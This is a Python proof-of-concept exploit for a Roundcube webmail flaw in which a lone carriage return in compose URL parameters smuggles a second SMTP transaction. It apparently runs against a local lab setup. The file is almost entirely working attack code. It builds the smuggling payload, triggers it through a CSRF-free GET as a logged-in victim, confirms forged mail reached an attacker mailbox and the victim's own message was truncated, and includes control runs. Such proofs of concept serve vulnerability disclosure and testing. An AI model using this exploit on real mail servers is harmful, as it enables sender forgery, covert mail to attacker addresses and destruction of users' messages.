#!/usr/bin/env python3
# Requirements: python3 (3.8+).  Third-party: requests  [pip install requests].  Everything else is stdlib.
# =============================================================================
# Roundcube: a bare CR in a compose parameter reaches the SMTP layer as a
#            second, attacker-authored SMTP transaction.
#
# The compose action copies *every* GET parameter (other than task|action) into
# the compose session verbatim (no CR/LF filtering, no length limit), and the
# send path writes the ones it knows about straight into outgoing message
# headers (`In-Reply-To`, `References`, `Message-ID`).  Mail_mime's header
# folding only recognises \r?\n, so a LONE CR survives into the DATA stream.
#
# There, Net_SMTP::quotedata() dot-stuffs *before* it normalises newlines:
#
#     $data = preg_replace('/^\./m',       '..',    $data);   // ^ matches only after \n
#     $data = preg_replace('/(?:\r\n|\n|\r(?!\n))/', "\r\n", $data);
#
# A '.' that follows a lone CR therefore misses the dot-stuffing pass and is
# expanded to a line containing only '.', which ends DATA.  Everything the
# attacker put after it is then executed by the SMTP server as commands.
#
# Consequence: the victim's *authenticated submission session* emits a SECOND
# message -- forged sender, attacker-chosen envelope recipient that appears
# nowhere in the victim's compose form -- and the message the victim actually
# wrote is destroyed (it is left truncated at the point DATA ended).
#
# Oracles (independent of the application under test):
#   1. the injected message is read straight out of the attacker-chosen
#      recipient's INBOX over IMAP -- a mailbox the victim's form never mentions
#   2. the MTA's own log, showing the envelope (`from=`, `to=`) of a queue item
#      the application never asked for
#
# LEGS
#   V1  forged non-null envelope sender   MAIL FROM:<c@l>          (in-reply-to)
#   V2  null sender (policy-robust)       MAIL FROM:<>            (in-reply-to)
#   V3  the same primitive through a second outbound header, `message-id`
#   C1  identical bytes, every bare CR -> real CRLF  (Mail_mime folds it away)
#   C2  identical bytes MINUS the lone dot            (header injection only)
#
# Usage:
#   python3 poc.py                                                    # 1.6.19
#   python3 poc.py --url http://localhost:8083 --imap-port 1146 \
#                  --container rcprod2-mail                           # 1.7.4
#   python3 poc.py --help
# =============================================================================
import argparse
import imaplib
import os
import re
import ssl
import subprocess
import sys
import time
from urllib.parse import quote

import requests
requests.packages.urllib3.disable_warnings()

ACCOUNTS = {
    "alice":   ("alice@lab.local",   "Alice123!"),
    "bob":     ("bob@lab.local",     "Bob123!"),
    "mallory": ("mallory@lab.local", "Mallory123!"),
}
FORGED_FROM = "ceo@lab.local"


# --------------------------------------------------------------------- HTTP
class Webmail:
    def __init__(self, base, user, password):
        self.base = base.rstrip("/")
        self.user, self.pw = user, password
        self.s = requests.Session()
        self.s.verify = False
        self.token = None

    def _token(self, text):
        m = re.search(r'"request_token":"([^"]+)"', text) or \
            re.search(r'name="_token"\s+value="([^"]+)"', text)
        if m:
            self.token = m.group(1)

    def login(self):
        r = self.s.get(self.base + "/", timeout=20)
        self._token(r.text)
        r = self.s.post(self.base + "/?_task=login", timeout=20, data={
            "_token": self.token, "_task": "login", "_action": "login",
            "_timezone": "_default_", "_url": "",
            "_user": self.user, "_pass": self.pw,
        })
        self._token(r.text)
        return '"task":"mail"' in self.s.get(self.base + "/?_task=mail", timeout=20).text

    def get(self, path):
        r = self.s.get(self.base + path, timeout=30)
        self._token(r.text)
        return r

    def post(self, path, data):
        data = dict(data)
        if self.token:
            data.setdefault("_token", self.token)
        r = self.s.post(self.base + path, data=data, timeout=30)
        self._token(r.text)
        return r


def compose_id(text, url=""):
    for m in (re.search(r"[?&]_id=([A-Za-z0-9]+)", url),
              re.search(r'"compose_id":"([^"]+)"', text),
              re.search(r'name="_id"\s+value="([^"]+)"', text)):
        if m:
            return m.group(1)
    return None


# --------------------------------------------------------------------- IMAP
def _ctx():
    c = ssl.create_default_context()
    c.check_hostname = False
    c.verify_mode = ssl.CERT_NONE
    return c


def _imap(host, port, who):
    M = imaplib.IMAP4(host, port)
    M.starttls(_ctx())
    M.login(*ACCOUNTS[who])
    return M


def purge(host, port, mark):
    """Remove anything this PoC produced, from every account it touches."""
    for who in ("alice", "bob", "mallory"):
        try:
            M = _imap(host, port, who)
        except Exception:
            continue
        try:
            for box in ("INBOX", "Sent"):
                try:
                    M.select(box)
                except Exception:
                    continue
                uids = set()
                for pat in (f'SUBJECT "{mark}"', f'TEXT "{mark}"',
                            f'HEADER SUBJECT "INJ-{mark}"', f'TEXT "INJ-{mark}"'):
                    try:
                        uids |= set(M.uid("search", None, pat)[1][0].split())
                    except Exception:
                        pass
                for u in uids:
                    M.uid("store", u, "+FLAGS", "(\\Deleted)")
                if uids:
                    try:
                        M.expunge()
                    except Exception:
                        pass
        finally:
            M.logout()


def wait_for(host, port, who, pred, tries=15, delay=1.0):
    """Poll a mailbox until pred(raw_bytes) is true; return (True, raw)."""
    for _ in range(tries):
        try:
            M = _imap(host, port, who)
            M.select("INBOX")
            uids = M.uid("search", None, "ALL")[1][0].split()
            for u in reversed(uids):
                d = M.uid("FETCH", u, "(BODY[])")[1]
                if d and d[0] and d[0][1]:
                    if pred(d[0][1]):
                        M.logout()
                        return True, d[0][1]
            M.logout()
        except Exception:
            pass
        time.sleep(delay)
    return False, b""


def hdr(raw, name):
    """First un-folded value of a header, from the raw delivered bytes."""
    if not raw:
        return None
    head = raw.split(b"\r\n\r\n", 1)[0].decode("utf-8", "replace")
    head = re.sub(r"\r\n[ \t]", " ", head)          # unfold
    for line in head.splitlines():
        if line.lower().startswith(name.lower() + ":"):
            return line.split(":", 1)[1].strip()
    return None


# --------------------------------------------------------------------- legs
def build_payload(mark, env_from, env_to, forged_subject, forged_body):
    """Bytes placed in the `in-reply-to` URL parameter.

    Geometry: this value goes through Mail_mime::encodeHeader(), which (for the
    structured `other_headers` set) re-joins the value on spaces and applies
    wordwrap($value, 76, "\\r\\n ").  The fold can therefore only land on a
    space, and the `MAIL FROM:` / `RCPT TO:` / `DATA` lines must be short
    enough -- and positioned -- that any fold lands after them; a fold inside a
    command would split it (observed as 501/500 from the MTA).  The payload
    below is the geometry that survives the real encoder; it is asserted by the
    end-to-end result rather than assumed.
    """
    return ("A\r.\r"
            f"MAIL FROM:<{env_from}>\r"
            f"RCPT TO:<{env_to}>\r"
            "DATA\r"
            f"From: {FORGED_FROM}\r"
            f"Subject: {forged_subject}\r"
            "\r"
            f"{forged_body}\r"
            ".\r"
            "QUIT")


def maillog(container, n=40):
    for path in ("/var/log/mail.log", "/var/log/maillog"):
        r = subprocess.run(["docker", "exec", container, "sh", "-c",
                            f"tail -n {n} {path} 2>/dev/null"],
                           capture_output=True, text=True)
        if r.stdout.strip():
            return r.stdout
    return ""


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://localhost:8085")
    ap.add_argument("--imap-host", default="127.0.0.1")
    ap.add_argument("--imap-port", type=int, default=1147)
    ap.add_argument("--container", default="rcprod3-mail")
    ap.add_argument("--victim", default="alice")
    ap.add_argument("--legit-to", default="bob")
    ap.add_argument("--marker", default=None)
    ap.add_argument("--keep", action="store_true",
                    help="leave the delivered artefacts in place for inspection")
    ap.add_argument("--dump-dir", default=None,
                    help="write the raw delivered bytes of every leg here "
                         "(captured at the moment they exist -- later legs' purge "
                         "would otherwise consume them)")
    a = ap.parse_args()

    victim_addr = ACCOUNTS[a.victim][0]
    legit_to = ACCOUNTS[a.legit_to][0]
    mark = a.marker or f"CRSMTP{int(time.time()) % 100000}"
    fbody = f"INJ-{mark}-BODY"

    print(f"[*] webmail        : {a.url}")
    print(f"[*] victim         : {victim_addr}  (clicks one link, presses Send)")
    print(f"[*] form recipient : {legit_to}")
    print(f"[*] injected to    : mallory@lab.local   <-- never appears in the victim's form")
    print(f"[*] marker         : {mark}")

    print("[0] cleaning up previous runs ...")
    purge(a.imap_host, a.imap_port, mark)

    web = Webmail(a.url, *ACCOUNTS[a.victim])
    if not web.login():
        print("    login FAILED -- check --url/--victim"); return 2
    print(f"[1] logged in as the victim (token {str(web.token)[:10]})")

    results = {}

    # Each leg carries its own subject suffix; every leg purges first, so a leg
    # can only ever observe a message it caused itself.
    def run_leg(leg, param, env_from, label, mutate=None):
        print(f"\n[{leg}] {label}")
        purge(a.imap_host, a.imap_port, mark)
        lsubj = f"INJ-{mark}-{leg}"
        payload = build_payload(mark, env_from, "mallory@lab.local", lsubj, fbody)
        if mutate:
            payload = mutate(payload)
        r = web.get(f"/?_task=mail&_action=compose&{param}={quote(payload, safe='')}")
        pid = compose_id(r.text, r.url)
        print(f"     GET /?_action=compose&{param}=<payload>  -> HTTP {r.status_code}, "
              f"compose id={pid}  (plain GET, no CSRF token)")
        if not pid:
            results[leg] = (False, b"", lsubj)
            print("     !! compose window not created")
            return
        web.post("/?_task=mail&_action=send", {
            "_task": "mail", "_action": "send", "_id": pid, "_framed": "1",
            "_from": web.user, "_to": legit_to,
            "_subject": f"{mark}-{leg}", "_message": f"benign body {mark}",
        })
        found, raw = wait_for(a.imap_host, a.imap_port, "mallory",
                              lambda b: lsubj.encode() in b, tries=8)
        results[leg] = (found, raw, lsubj)
        print(f"     -> mallory's INBOX (a mailbox the victim never addressed): "
              f"{'DELIVERED' if found else 'nothing'}")
        if found:
            print(f"        delivered From    : {hdr(raw, 'From')}")
            print(f"        delivered Subject : {hdr(raw, 'Subject')}")
            print(f"        forged body present: {fbody.encode() in raw}")

        # what the victim's own send produced for the address they DID type
        bfound, braw = wait_for(a.imap_host, a.imap_port, a.legit_to,
                                lambda b: f"{mark}-{leg}".encode() in b, tries=5)
        note = "nothing"
        if bfound:
            sep = b"\r\n\r\n"
            if sep in braw:
                tail = braw.rsplit(sep, 1)[-1]
                note = "a message arrived, body = %d byte(s)" % len(tail)
            else:
                note = "a header-only message arrived -- NO header/body separator at all"
        print(f"     -> {legit_to} (the address in the victim's form): {note}")
        if a.dump_dir and (raw or braw):
            os.makedirs(a.dump_dir, exist_ok=True)
            if raw:
                open(f"{a.dump_dir}/{leg}-mallory.eml", "wb").write(raw)
            if braw:
                open(f"{a.dump_dir}/{leg}-{a.legit_to}.eml", "wb").write(braw)

    # --- positive legs -----------------------------------------------------
    run_leg("V1", "in-reply-to", "c@l", "bare CR, forged non-null envelope sender  MAIL FROM:<c@l>")
    run_leg("V2", "in-reply-to", "", "bare CR, NULL envelope sender (accepted by any "
                                     "submission server)  MAIL FROM:<>")
    run_leg("V3", "message-id", "", "bare CR carried by the second outbound header (`message-id`), null sender")

    # --- negative controls -------------------------------------------------
    run_leg("C1", "in-reply-to", "", "CONTROL A: identical bytes but every bare CR is a real CRLF "
                                     "-> Mail_mime's /\\r?\\n[\\s\\t]*/ folds the payload away",
            mutate=lambda p: p.replace("\r", "\r\n"))
    run_leg("C2", "in-reply-to", "", "CONTROL B: identical bytes MINUS the lone dot "
                                     "-> header injection still happens, but DATA never terminates",
            mutate=lambda p: p.replace("\r.\r", "\r", 1))

    print("\n[D] MTA log for this run (queue items the application never asked for)")
    log = maillog(a.container, 80)
    for ln in log.splitlines():
        if mark in ln:
            print("    log|", ln[:210])

    print("\n" + "=" * 78)
    for leg, (found, _raw, _s) in results.items():
        print(f"  {leg:3s}: {'DELIVERED' if found else 'nothing'}")
    v_any = any(results.get(l, (False,))[0] for l in ("V1", "V2", "V3"))
    c_any = any(results.get(l, (False,))[0] for l in ("C1", "C2"))
    print()
    if v_any and not c_any:
        print("VERDICT: VULNERABLE -- the victim's authenticated submission session emitted a")
        print("         SECOND SMTP transaction whose envelope and message the victim never wrote.")
        print("         The injected message was delivered to a mailbox that appears nowhere in")
        print("         the victim's compose form.  Both controls are clean: no second transaction")
        print("         without the lone dot, and none when the bare CRs are real CRLFs.")
    else:
        print("VERDICT: not reproduced as designed -- inspect the legs above.")
    print("=" * 78)

    if a.keep:
        print("\n[cleanup] SKIPPED (--keep); artefacts left in place")
    else:
        print("\n[cleanup] removing artefacts ...")
        purge(a.imap_host, a.imap_port, mark)
    return 0 if (v_any and not c_any) else 1


if __name__ == "__main__":
    sys.exit(main())
